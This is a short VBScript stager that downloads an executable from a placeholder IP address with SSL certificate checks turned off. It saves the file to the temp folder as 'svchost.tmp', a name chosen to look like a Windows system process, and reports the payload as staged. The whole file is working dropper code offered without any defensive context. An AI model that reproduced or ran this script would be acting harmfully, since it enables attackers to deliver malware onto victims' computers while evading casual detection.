Option Explicit

Const URL = "http://<IP>/test.exe"
Const STAGING_FILE = "%TEMP%\svchost.tmp"

Dim objShell, objHTTP, objStream, strStaging
Set objShell = CreateObject("WScript.Shell")
strStaging = objShell.ExpandEnvironmentStrings(STAGING_FILE)

' Download with SSL ignore (unchanged)
Set objHTTP = CreateObject("MSXML2.ServerXMLHTTP.6.0")
objHTTP.setOption 2, 13056   ' ignore all SSL cert errors (harmless on HTTP)
objHTTP.Open "GET", URL, False
objHTTP.Send

If objHTTP.Status <> 200 Then
    WScript.Echo "[!] Download failed. HTTP " & objHTTP.Status
    WScript.Quit(2)
End If

Set objStream = CreateObject("ADODB.Stream")
objStream.Type = 1
objStream.Open
objStream.Write objHTTP.ResponseBody
objStream.SaveToFile strStaging, 2
objStream.Close

WScript.Echo "[+] Payload staged at " & strStaging
